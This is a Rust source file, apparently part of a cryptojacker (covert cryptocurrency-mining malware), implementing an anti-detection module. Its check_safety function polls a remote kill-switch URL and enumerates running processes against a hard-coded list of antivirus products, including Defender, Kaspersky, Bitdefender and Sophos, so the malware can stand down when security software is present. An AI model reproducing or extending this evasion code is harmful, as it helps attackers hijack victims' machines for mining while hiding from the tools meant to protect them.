use reqwest::Client;
use sysinfo::{SystemExt, ProcessExt};
use crate::errors::CryptojackerError;

pub struct AntiDetection;

impl AntiDetection {
    pub async fn check_safety(kill_switch_url: &str) -> Result<bool, CryptojackerError> {
        // Check kill switch URL
        let client = Client::new();
        match client.get(kill_switch_url).send().await {
            Ok(response) => {
                if response.status().is_success() {
                    let text = response.text().await?;
                    if text.trim().to_lowercase() == "kill" {
                        log::warn!("Kill switch activated");
                        return Ok(false);
                    }
                }
            }
            Err(e) => {
                log::warn!("Failed to check kill switch: {}", e);
                // Continue if kill switch check fails
            }
        }

        // Check for antivirus processes
        let av_processes = [
            "avastui.exe", "avgui.exe", "msmpeng.exe", "clamav", "eset",
            "norton", "mcafee", "bitdefender", "kaspersky", "sophos"
        ];

        let mut sys = sysinfo::System::new_all();
        sys.refresh_all();

        for process in sys.processes().values() {
            let name: String = process.name().to_string().to_lowercase();
            for av_proc in &av_processes {
                if name.contains(av_proc) {
                    log::warn!("Antivirus detected: {}", name);
                    return Ok(false);
                }
            }
        }

        Ok(true)
    }
}